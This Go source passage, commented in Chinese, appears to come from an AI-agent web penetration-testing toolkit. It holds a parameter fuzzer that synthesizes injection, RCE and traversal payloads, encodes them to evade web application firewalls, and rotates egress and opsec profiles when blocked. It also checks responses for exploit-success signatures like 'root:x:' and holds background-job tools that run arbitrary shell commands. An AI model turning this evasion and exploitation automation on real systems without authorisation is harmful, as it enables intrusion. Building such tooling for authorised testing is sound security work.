						_ = opsec.RotateTargetProfile(t.taskID, fHost)
						_ = triggerEgressRotate(t.taskID, fHost, string(fc.Class))
					}
					vendor := fc.WAFVendor
					if wafWavesUsed > 3 && vendor != "generic" {
						vendor = "generic"
					}
					for _, cls := range []string{"sqli", "xss", "rce", "traversal", "ssrf", "deserialization", "prototype_pollution", "crlf"} {
						if authLocked {
							break
						}
						for _, cand := range payload.SynthesizeAdaptivePayloads(payload.AdaptiveSpec{
							VulnClass: cls,
							WAFVendor: vendor,
							StackHint: stackHint,
							BaseValue: args.BaseValue,
						}) {
							if !unlimitedWaveSize && waveAdded >= waveBudget {
								break
							}
							if !seenAdaptive[cand.Payload] {
								seenAdaptive[cand.Payload] = true
								mutations = append(mutations, cand.Payload)
								waveAdded++
							}
							for _, enc := range []string{"double_url", "chunked_comment", "unicode_fullwidth", "html_entity_dec", "url_case_mix"} {
								if !unlimitedWaveSize && waveAdded >= waveBudget {
									break
								}
								encP := payload.TransformWebPayload(cand.Payload, enc)
								if encP != "" && !seenAdaptive[encP] {
									seenAdaptive[encP] = true
									mutations = append(mutations, encP)
									waveAdded++
								}
							}
						}
					}
					if waveAdded == 0 {
						unlimitedWAFWaves = false
						maxWAFWaves = wafWavesUsed
					}
					if authLocked {
						break
					}
				} else if resp.StatusCode >= 200 && resp.StatusCode < 300 {
					RecordTargetGuardSuccess(t.taskID, targetURL)
					if wafWavesUsed > 0 && lastBypassTrigger != "" && resp.StatusCode != 403 {
						hdrMap := map[string]string{}
						for hk, hv := range respHeaders {
							if len(hv) > 0 {
								hdrMap[hk] = hv[0]
							}
						}
						if softFC := ClassifyFailure(resp.StatusCode, hdrMap, rawBody); softFC.Class == FailNone {
							fHost := extractHostFromRawURL(targetURL)
							hdrTrick := ""
							for _, hk := range []string{"X-Original-URL", "X-Rewrite-URL", "X-Forwarded-For", "X-HTTP-Method-Override"} {
								if v := req.Header.Get(hk); v != "" {
									hdrTrick = hk + ": " + v
									break
								}
							}
							tb.RecordBreakthrough(fHost, lastBypassTrigger, targetURL, "fuzz_param", payloadDesc, "", req.Header.Get("Content-Type"), hdrTrick, t.egressProxy, opsec.ActiveProfileForTarget(t.taskID, fHost).ID)
						} else {
							tb.RecordFailure(softFC)
						}
					}
				}

				if resp.StatusCode != baseStatus && baseStatus != 0 {
					if resp.StatusCode == 500 {
						severity = "HIGH"
						clue = fmt.Sprintf("后端抛出 500 未捕获异常（基线: %d）", baseStatus)
					} else if (baseStatus == 401 || baseStatus == 403) && resp.StatusCode == 200 {
						severity = "CRITICAL"
						clue = fmt.Sprintf("鉴权状态绕过：由 %d 跃迁为 200 OK！", baseStatus)
					} else {
						severity = "MEDIUM"
						clue = fmt.Sprintf("状态码异变 (%d -> %d)", baseStatus, resp.StatusCode)
					}
				}

				if (strings.Contains(rawBody, "9801547") && !strings.Contains(baseBodyStr, "9801547") && !strings.Contains(payloadDesc, "9801547")) ||
					((strings.Contains(payloadDesc, "{{7*7}}") || strings.Contains(payloadDesc, "${7*7}") || strings.Contains(payloadDesc, "<%= 7*7 %>")) &&
						strings.Contains(rawBody, "49") && !strings.Contains(baseBodyStr, "49") && !strings.Contains(payloadDesc, "49")) {
					severity = "CRITICAL"
					clue += " [SSTI 模板算术求值执行]"
				}

				if strings.Contains(rawBody, "artex_xss_canary") && !strings.Contains(baseBodyStr, "artex_xss_canary") && !strings.Contains(rawBody, "&lt;svg") {
					severity = "HIGH"
					clue += " [未转义 XSS Canary 反射]"
				}
				if respHeaders != nil && respHeaders.Get("X-Artex-CRLF") == "1" && !baseHasCRLFHeader {
					severity = "HIGH"
					clue += " [CRLF 响应头拆分注入]"
				}

				if dur > baseDuration+3500 {
					severity = "HIGH"
					clue += fmt.Sprintf(" [时间盲注延时嫌疑: +%dms]", dur-baseDuration)
				}

				for _, leakSig := range []string{"sql syntax", "sqlstate[", "syntax error", "fatal error", "stack trace", "stacktrace", "traceback (most recent", "unserialize()", "objectinputstream", "unhandled exception"} {
					if strings.Contains(bodyStr, leakSig) && !strings.Contains(baseBodyStr, leakSig) {
						if severity == "INFO" || severity == "MEDIUM" || severity == "LOW" {
							severity = "HIGH"
						}
						clue += " [敏感报错与堆栈/反序列化泄露]"
						break
					}
				}

				payloadLow := strings.ToLower(payloadDesc)
				for _, rceSig := range []string{"root:x:", "[extensions]", "uid="} {
					if strings.Contains(bodyStr, rceSig) && !strings.Contains(baseBodyStr, rceSig) && !strings.Contains(payloadLow, rceSig) {
						severity = "CRITICAL"
						clue += " [敏感文件读取或命令执行回显]"
						break
					}
				}

				if clue == "" && absInt(delta) > 150 {
					severity = "LOW"
					clue = fmt.Sprintf("响应长度显著偏移 (Δ %d bytes)", delta)
				}

				if clue != "" {
					descOut := payloadDesc
					if fb := EffectiveMaxFieldBytes(); fb > 0 && len(descOut) > fb {
						descOut = truncateUTF8Bytes(descOut, fb)
					}
					anomalies = append(anomalies, Anomaly{
						PayloadDescription: descOut,
						StatusCode:         resp.StatusCode,
						ResponseLength:     len(body),
						DeltaBytes:         delta,
						DurationMs:         dur,
						Severity:           severity,
						Clue:               clue,
					})
				}
			}

			sort.Slice(anomalies, func(i, j int) bool {
				rank := map[string]int{"CRITICAL": 4, "HIGH": 3, "MEDIUM": 2, "LOW": 1, "INFO": 0}
				return rank[anomalies[i].Severity] > rank[anomalies[j].Severity]
			})

			clueSeen := map[string]bool{}
			for _, an := range anomalies {
				if an.Severity != "CRITICAL" && an.Severity != "HIGH" {
					continue
				}
				dedupClue := an.Severity + "|" + an.Clue
				if clueSeen[dedupClue] {
					continue
				}
				clueSeen[dedupClue] = true
				pClass := ClassInfoLeak
				if strings.Contains(an.Clue, "鉴权") {
					pClass = ClassAuthBypass
				} else if strings.Contains(an.Clue, "SSTI") {
					pClass = ClassCodeExecution
				} else if strings.Contains(an.Clue, "敏感文件") {
					pClass = ClassArbitraryRead
				}
				t.persistPrimitive(0, Primitive{
					Class:      pClass,
					Name:       fmt.Sprintf("fuzz_param %s anomaly on %s [%s]", an.Severity, targetURL, args.ParamName),
					Confidence: "observed",
					Yields: []Capability{
						{Type: "ANOMALY", Key: strings.ToUpper(paramIn), Value: an.PayloadDescription},
					},
					Context: map[string]any{
						"url":         targetURL,
						"param":       args.ParamName,
						"clue":        an.Clue,
						"status":      an.StatusCode,
						"source_tool": "fuzz_param",
					},
				}, false)
				if rt := t.CRSRuntime(); rt != nil {
					rt.QueueHTTPSeed(CRSSeedPayload{
						Kind:      "http",
						SinkClass: normalizeFuzzParamSinkClass(an.Clue, an.PayloadDescription),
						Method:    method,
						Path:      targetURL,
						Param:     args.ParamName,
						Pattern:   an.PayloadDescription,
						Source:    "fuzz_param",
					})
				}
			}

			suggestedValidators := make([]map[string]any, 0, 6)
			valSeen := map[string]bool{}
			for _, an := range anomalies {
				if an.Severity != "CRITICAL" && an.Severity != "HIGH" {
					continue
				}
				vc := "info_leak"
				clLow := strings.ToLower(an.Clue)
				switch {
				case strings.Contains(clLow, "sql"):
					vc = "sqli"
				case strings.Contains(clLow, "ssti"):
					vc = "ssti"
				case strings.Contains(clLow, "xss"):
					vc = "xss"
				case strings.Contains(clLow, "ssrf"):
					vc = "ssrf"
				case strings.Contains(clLow, "rce") || strings.Contains(clLow, "command"):
					vc = "rce"
				case strings.Contains(clLow, "鉴权") || strings.Contains(clLow, "auth") || strings.Contains(clLow, "idor"):
					vc = "auth"
				case strings.Contains(clLow, "敏感文件") || strings.Contains(clLow, "traversal") || strings.Contains(clLow, "lfi"):
					vc = "traversal"
				case strings.Contains(clLow, "xxe"):
					vc = "xxe"
				}
				if valSeen[vc] || len(suggestedValidators) >= 6 {
					continue
				}
				valSeen[vc] = true
				suggestedValidators = append(suggestedValidators, map[string]any{
					"tool":      "validate_finding",
					"vulnclass": vc,
					"url":       targetURL,
					"param":     args.ParamName,
					"param_in":  paramIn,
					"method":    method,
					"anomaly":   an.Clue,
				})
			}

			return jsonResult(map[string]any{
				"target_url":           targetURL,
				"parameter":            args.ParamName,
				"param_location":       paramIn,
				"exploitation_mode":    mode,
				"base_status":          baseStatus,
				"stack_hint":           stackHint,
				"waf_adapted":          wafWavesUsed > 0,
				"tested_mutations":     len(mutations),
				"anomalies_count":      len(anomalies),
				"anomalies":            anomalies,
				"suggested_validators": suggestedValidators,
				"guidance":             "已将检测到的高危异变按严重度排序。优先按 suggested_validators 调用 validate_finding 获取加密验证标记（validate:...:pass），必要时辅以 poc_scaffold 执行自动闭环验证。",
			})
		},
	)
}

// ============================================================================
// 8. Daemon Background Job Management Harness (job_start, job_status, etc.)
// ============================================================================

type bgJob struct {
	ID          string        `json:"id"`
	TaskID      int64         `json:"task_id,omitempty"`
	Command     string        `json:"command"`
	Cmd         *exec.Cmd     `json:"-"`
	LogFile     string        `json:"log_file"`
	StartTime   time.Time     `json:"start_time"`
	CompletedAt time.Time     `json:"-"`
	Done        bool          `json:"done"`
	ExitCode    int           `json:"exit_code"`
	stopCh      chan struct{} `json:"-"`
	stopOnce    sync.Once     `json:"-"`
	mu          sync.Mutex    `json:"-"`
}

func (j *bgJob) signalStop() {
	if j == nil {
		return
	}
	j.stopOnce.Do(func() {
		if j.stopCh != nil {
			close(j.stopCh)
		}
	})
}

const (
	maxTrackedBGJobs     = 128
	bgJobRetentionWindow = 10 * time.Minute
)

var (
	bgJobsMu sync.Mutex
	bgJobs   = make(map[string]*bgJob)
)

// evictCompletedBGJobsLocked removes expired completed jobs and enforces maxTrackedBGJobs.
// Caller must hold bgJobsMu.
func evictCompletedBGJobsLocked(now time.Time) {
	for id, j := range bgJobs {
		if j == nil {
			delete(bgJobs, id)
			continue
		}
		j.mu.Lock()
		done := j.Done
		completedAt := j.CompletedAt
		startTime := j.StartTime
		j.mu.Unlock()
		if !done {
			continue
		}
		ref := completedAt
		if ref.IsZero() {
			ref = startTime
		}
		if now.Sub(ref) > bgJobRetentionWindow {
			delete(bgJobs, id)
		}
	}
	if len(bgJobs) <= maxTrackedBGJobs {
		return
	}
	type doneEntry struct {
		id string
		ts time.Time
	}
	var finished []doneEntry
	for id, j := range bgJobs {
		j.mu.Lock()
		done := j.Done
		ts := j.CompletedAt
		if ts.IsZero() {
			ts = j.StartTime
		}
		j.mu.Unlock()
		if done {
			finished = append(finished, doneEntry{id: id, ts: ts})
		}
	}
	sort.Slice(finished, func(i, j int) bool {
		return finished[i].ts.Before(finished[j].ts)
	})
	for _, item := range finished {
		if len(bgJobs) <= maxTrackedBGJobs {
			break
		}
		delete(bgJobs, item.id)
	}
}

func bgJobVisibleToTask(job *bgJob, taskID int64) bool {
	if job == nil {
		return false
	}
	if taskID > 0 && job.TaskID > 0 && job.TaskID != taskID {
		return false
	}
	return true
}

// StopTaskBackgroundJobs kills any running job_start processes belonging to taskID
// and clears its in-memory job registry entries.
func StopTaskBackgroundJobs(taskID int64) {
	if taskID <= 0 {
		return
	}
	bgJobsMu.Lock()
	var victims []*bgJob
	for id, job := range bgJobs {
		if job.TaskID == taskID {
			victims = append(victims, job)
			delete(bgJobs, id)
		}
	}
	bgJobsMu.Unlock()

	for _, job := range victims {
		job.signalStop()
		job.mu.Lock()
		done := job.Done
		job.mu.Unlock()
		if !done {
			_ = sandbox.ActiveRunner().StopBackground(context.Background(), job.ID)
			job.mu.Lock()
			job.Done = true
			job.ExitCode = -9
			if job.CompletedAt.IsZero() {
				job.CompletedAt = time.Now()
			}
			job.mu.Unlock()
		}
	}
}

func (t *ToolSet) jobStart() actool.CoreTool {
	return writeTool(
		"job_start",
		"【任务级后台作业启动器】在后台异步启动耗时扫描、模糊测试（Fuzzing）或长脚本，进程跨 Assistant 轮次持续存活运行。\n"+
			"命令输出自动重定向到专属日志文件，避免单回合执行超时或长输出阻塞对话。\n"+
			"返回：job_id、日志文件路径与进程状态，后续配合 job_status / job_output 取回结果。",
		obj(map[string]any{
			"command": str("要在后台执行的完整命令（例：python test_fuzz.py 或 nuclei -u http://target...）"),
			"job_id":  str("自定义作业标识（可选，留空则自动生成）"),
		}, "command"),
		func(ctx context.Context, in json.RawMessage) (actool.Result, error) {
			var args struct {
				Command string `json:"command"`
				JobID   string `json:"job_id"`
			}
			if err := json.Unmarshal(in, &args); err != nil {
				return toolErrorf("参数解析失败: %v", err), nil
			}

			cmdStr := strings.TrimSpace(args.Command)
			if cmdStr == "" {
				return toolError("command 必填"), nil
			}
			if t.dryRun || t.EffectiveExploitationMode() == db.ExploitationModeDryRun {
				return toolError("【Dry-Run / Program Profile 拦截】dry-run 模式禁止启动异步后台执行作业 job_start"), nil
			}

			// 资源自适应容量探测与 OOM 防护 (Layer 2)
			cap := resource.Detect("")
			if cap.MemAvailable > 0 && cap.MemAvailable < 128*1024*1024 {
				return toolErrorf("宿主可用内存不足 128MB (%d MB 可用)，为防 OOM 拒绝启动新后台作业", cap.MemAvailable/(1024*1024)), nil
			}
			release, err := resource.AcquireJob(ctx, t.taskID)
			if err != nil {
				return toolErrorf("后台作业资源限制: %v", err), nil
			}

			jobID := args.JobID
			if jobID == "" {
				jobID = fmt.Sprintf("job_%d", time.Now().UnixNano())
			}

			st, startErr := sandbox.ActiveRunner().StartBackground(ctx, jobID, sandbox.ExecRequest{
				ShellCommand: cmdStr,
				WorkingDir:   t.runDir,
				Env:          workerBashEnv(t.taskID, t.egressProxy, t.egressCA),
			})
			if startErr != nil {
				release()
				return toolErrorf("启动后台进程失败: %v", startErr), nil
			}

			job := &bgJob{
				ID:        st.JobID,
				TaskID:    t.taskID,
				Command:   cmdStr,
				LogFile:   st.LogFile,
				StartTime: time.Now(),
				stopCh:    make(chan struct{}),
			}

			bgJobsMu.Lock()
			evictCompletedBGJobsLocked(time.Now())
			bgJobs[st.JobID] = job
			bgJobsMu.Unlock()

			// Release job capacity slot once background process terminates or ctx/stopCh cancels.
			go func(j *bgJob, rel func()) {
				defer rel()
				ticker := time.NewTicker(500 * time.Millisecond)
				defer ticker.Stop()
				for {
					select {
					case <-ctx.Done():
						return
					case <-j.stopCh:
						return
					case <-ticker.C:
						cur, err := sandbox.ActiveRunner().StatusBackground(ctx, j.ID, 64)
						if err != nil || (cur != nil && cur.Done) {
							j.mu.Lock()
							j.Done = true
							if cur != nil {
								j.ExitCode = cur.ExitCode
								if cur.LogFile != "" {
									j.LogFile = cur.LogFile
								}
							}
							if j.CompletedAt.IsZero() {
								j.CompletedAt = time.Now()
							}
							j.mu.Unlock()
							bgJobsMu.Lock()
							evictCompletedBGJobsLocked(time.Now())
							bgJobsMu.Unlock()
							return
						}
					}
				}
			}(job, release)

			return jsonResult(map[string]any{
				"job_id":     st.JobID,
				"command":    cmdStr,
				"pid":        st.PID,
				"log_file":   st.LogFile,
				"status":     "running",
				"start_time": job.StartTime.Format("15:04:05"),
			})
		},
	)
}

func (t *ToolSet) jobStatus() actool.CoreTool {
	return readTool(
		"job_status",
		"【后台作业状态查询器】查看指定后台作业的运行状态、执行耗时、是否完成及退出码。\n"+
			"job_id 留空时列出当前所有已知后台作业清单。",
		obj(map[string]any{
			"job_id": str("作业唯一标识（留空返回所有作业）"),
		}),
		func(ctx context.Context, in json.RawMessage) (actool.Result, error) {
			var args struct {
				JobID string `json:"job_id"`
			}
			_ = json.Unmarshal(in, &args)

			bgJobsMu.Lock()
			defer bgJobsMu.Unlock()
			evictCompletedBGJobsLocked(time.Now())

			if args.JobID != "" {
				job, ok := bgJobs[args.JobID]
				if !ok || !bgJobVisibleToTask(job, t.taskID) {
					return toolErrorf("未找到 job_id 为 %s 的作业", args.JobID), nil
				}
				if st, serr := sandbox.ActiveRunner().StatusBackground(ctx, job.ID, 64); serr == nil && st != nil {
					job.mu.Lock()
					job.Done = st.Done
					job.ExitCode = st.ExitCode
					if st.LogFile != "" {
						job.LogFile = st.LogFile
					}
					if st.Done && job.CompletedAt.IsZero() {
						job.CompletedAt = time.Now()
					}
					job.mu.Unlock()
				}
				job.mu.Lock()
				defer job.mu.Unlock()

				var logSize int64
				if !sandbox.ActiveRunner().IsRemote() && job.LogFile != "" {
					if fi, serr := os.Stat(job.LogFile); serr == nil && fi != nil {
						logSize = fi.Size()
					}
				}

				return jsonResult(map[string]any{
					"job_id":    job.ID,
					"task_id":   job.TaskID,
					"command":   job.Command,
					"done":      job.Done,
					"exit_code": job.ExitCode,
					"elapsed_s": int(time.Since(job.StartTime).Seconds()),
					"log_file":  job.LogFile,
					"log_bytes": logSize,
				})
			}

			list := []map[string]any{}
			for _, job := range bgJobs {
				if !bgJobVisibleToTask(job, t.taskID) {
					continue
				}
				if st, serr := sandbox.ActiveRunner().StatusBackground(ctx, job.ID, 64); serr == nil && st != nil {
					job.mu.Lock()
					job.Done = st.Done
					job.ExitCode = st.ExitCode
					if st.Done && job.CompletedAt.IsZero() {
						job.CompletedAt = time.Now()
					}
					job.mu.Unlock()
				}
				job.mu.Lock()
				list = append(list, map[string]any{
					"job_id":    job.ID,
					"task_id":   job.TaskID,
					"command":   job.Command,
					"done":      job.Done,
					"exit_code": job.ExitCode,
					"elapsed_s": int(time.Since(job.StartTime).Seconds()),
				})
				job.mu.Unlock()
			}
			return jsonResult(map[string]any{"jobs": list, "total": len(list)})
		},
	)
}

func (t *ToolSet) jobOutput() actool.CoreTool {
	return readTool(
		"job_output",
		"【后台作业日志提取器】提取指定后台作业的标准输出与错误日志内容，支持限制尾部行数，快速获取扫描与模糊测试结论。",
		obj(map[string]any{
			"job_id": str("作业唯一标识"),
			"tail":   intp("读取尾部最大行数（默认 100）"),
		}, "job_id"),
		func(ctx context.Context, in json.RawMessage) (actool.Result, error) {
			var args struct {
				JobID string `json:"job_id"`
				Tail  int    `json:"tail"`
			}
			if err := json.Unmarshal(in, &args); err != nil {
				return toolErrorf("参数解析失败: %v", err), nil
			}

			bgJobsMu.Lock()
			job, ok := bgJobs[args.JobID]
			bgJobsMu.Unlock()

			if !ok || !bgJobVisibleToTask(job, t.taskID) {
				return toolErrorf("未找到作业: %s", args.JobID), nil
			}

			rawOut := ""
			maxOutBytes := 256 * 1024
			if tLim := EffectiveTruncateLimit(); tLim > 0 && tLim > maxOutBytes {
				maxOutBytes = tLim
			}
			if st, serr := sandbox.ActiveRunner().StatusBackground(ctx, job.ID, maxOutBytes); serr == nil && st != nil {
				job.mu.Lock()
				job.Done = st.Done
				job.ExitCode = st.ExitCode
				if st.LogFile != "" {
					job.LogFile = st.LogFile
				}
				if st.Done && job.CompletedAt.IsZero() {
					job.CompletedAt = time.Now()
				}
				job.mu.Unlock()
				rawOut = st.Output
			}
			if rawOut == "" && job.LogFile != "" {
				data, err := os.ReadFile(job.LogFile)
				if err != nil {
					return toolErrorf("读取日志文件失败: %v", err), nil
				}
				rawOut = string(data)
			}

			lines := strings.Split(rawOut, "\n")
			tail := args.Tail
			if tail <= 0 {
				tail = 100
			}

			if len(lines) > tail {
				lines = lines[len(lines)-tail:]
			}

			job.mu.Lock()
			done := job.Done
			code := job.ExitCode
			job.mu.Unlock()

			outStr := strings.Join(lines, "\n")
			if tLim := EffectiveTruncateLimit(); tLim > 0 && len(outStr) > tLim {
				outStr = truncateUTF8Bytes(outStr, tLim)
			}

			return jsonResult(map[string]any{
				"job_id":      job.ID,
				"done":        done,
				"exit_code":   code,
				"lines_count": len(lines),
				"output":      outStr,
			})
		},
	)
}

func (t *ToolSet) jobStop() actool.CoreTool {
	return writeTool(
		"job_stop",
		"【后台作业终止器】强制终止指定的后台作业进程。",
		obj(map[string]any{
			"job_id": str("要终止的作业唯一标识"),
		}, "job_id"),
		func(ctx context.Context, in json.RawMessage) (actool.Result, error) {
			var args struct {
				JobID string `json:"job_id"`
			}
			if err := json.Unmarshal(in, &args); err != nil {
				return toolErrorf("参数解析失败: %v", err), nil
			}

			bgJobsMu.Lock()
			job, ok := bgJobs[args.JobID]
			bgJobsMu.Unlock()

			if !ok || !bgJobVisibleToTask(job, t.taskID) {
				return toolErrorf("未找到作业: %s", args.JobID), nil
			}

			job.signalStop()
			job.mu.Lock()
			defer job.mu.Unlock()

			if job.Done {
				return jsonResult(map[string]any{"job_id": job.ID, "status": "already_finished"})
			}

			_ = sandbox.ActiveRunner().StopBackground(ctx, job.ID)
			job.Done = true
			job.ExitCode = -9
			if job.CompletedAt.IsZero() {
				job.CompletedAt = time.Now()
			}

			return jsonResult(map[string]any{"job_id": job.ID, "status": "killed"})
		},
	)
}

// ============================================================================
// 9. Host Penetration Tools & Environment Discovery (host_tools)
// ============================================================================

func (t *ToolSet) hostTools() actool.CoreTool {
	return readTool(
		"host_tools",
		"【宿主渗透工具与环境探测器】查询宿主操作系统已安装的渗透测试二进制、网络客户端、逆向工具与解释器清单（nmap, nuclei, sqlmap, python, git 等）。\n"+
			"派发任务或执行 Bash 命令前先查这里，优先使用已安装的现成工具，避免用 Python 重复造轮子。",
		obj(map[string]any{}),
		func(_ context.Context, _ json.RawMessage) (actool.Result, error) {
			inv := hosttools.Inventory()
			var avail []map[string]any
			for _, item := range inv {
				if item.Available {
					avail = append(avail, map[string]any{
						"bin":      item.Bin,
						"purpose":  item.Purpose,
						"category": item.Category,
					})
				}
			}
			return jsonResult(map[string]any{
				"available_count": len(avail),
				"available_tools": avail,
				"summary":         hosttools.SummaryText(),
			})
		},
	)
}

func normalizeFuzzParamSinkClass(clue, payloadDesc string) string {
	clLow := strings.ToLower(strings.TrimSpace(clue))
	plLow := strings.ToLower(strings.TrimSpace(payloadDesc))
	switch {
	case strings.Contains(clLow, "ssti") || strings.Contains(clLow, "模板"):
		return "SSTI"
	case strings.Contains(clLow, "xss"):
		return "XSS"
	case strings.Contains(clLow, "crlf"):
		return "CRLF"
	case strings.Contains(clLow, "sql"):
		return "SQLI"
	case strings.Contains(clLow, "ssrf"):
		return "SSRF"
	case strings.Contains(clLow, "xxe"):
		return "DESER_XXE"
	case strings.Contains(clLow, "反序列化") || strings.Contains(clLow, "deser"):
		return "DESER"
	case strings.Contains(clLow, "鉴权") || strings.Contains(clLow, "auth") || strings.Contains(clLow, "idor"):
		return "AUTH_BYPASS"
	case strings.Contains(clLow, "敏感文件") || strings.Contains(clLow, "命令执行"):
		if strings.Contains(plLow, "../") || strings.Contains(plLow, `..\`) || strings.Contains(plLow, "passwd") || strings.Contains(plLow, "win.ini") {
			return "TRAVERSAL"
		}
		if strings.Contains(plLow, "uid=") || strings.Contains(plLow, ";") || strings.Contains(plLow, "|") || strings.Contains(plLow, "$(") || strings.Contains(plLow, "`") {
			return "CMDI"
		}
		return "TRAVERSAL"
	case strings.Contains(clLow, "traversal") || strings.Contains(clLow, "lfi"):
		return "TRAVERSAL"
	case strings.Contains(clLow, "时间盲注") || strings.Contains(clLow, "延时"):
		if strings.Contains(plLow, ";") || strings.Contains(plLow, "|") || strings.Contains(plLow, "$(") || strings.Contains(plLow, "ping ") {
			return "CMDI"
		}
		return "SQLI"
	case strings.Contains(clLow, "500") || strings.Contains(clLow, "堆栈") || strings.Contains(clLow, "报错"):
		switch {
		case strings.Contains(plLow, "{{") || strings.Contains(plLow, "${") || strings.Contains(plLow, "<%"):
			return "SSTI"
		case strings.Contains(plLow, "<"):
			return "XSS"
		case strings.Contains(plLow, "../") || strings.Contains(plLow, `..\`):
			return "TRAVERSAL"
		case strings.Contains(plLow, "'") || strings.Contains(plLow, `"`) || strings.Contains(plLow, "union") || strings.Contains(plLow, "select "):
			return "SQLI"
		}
		return "INFO_LEAK"
	default:
		return "INFO_LEAK"
	}
}
